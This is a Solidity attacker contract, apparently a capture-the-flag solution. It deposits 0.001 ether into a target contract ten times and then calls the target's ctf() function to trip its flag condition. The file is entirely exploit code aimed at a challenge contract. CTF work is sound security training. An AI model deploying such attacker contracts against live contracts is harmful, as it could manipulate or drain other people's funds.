// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface ITarget {
    function depositETH() payable external;
    function ctf() external;
}

contract Attacker {

    ITarget victim;

    function attack(address target) external payable {
        victim = ITarget(target);

        victim.depositETH{value:0.001 ether}();
        victim.depositETH{value:0.001 ether}();
        victim.depositETH{value:0.001 ether}();
        victim.depositETH{value:0.001 ether}();
        victim.depositETH{value:0.001 ether}();
        victim.depositETH{value:0.001 ether}();
        victim.depositETH{value:0.001 ether}();
        victim.depositETH{value:0.001 ether}();
        victim.depositETH{value:0.001 ether}();
        victim.depositETH{value:0.001 ether}();
        
        victim.ctf();

    }

    receive() external payable { }
}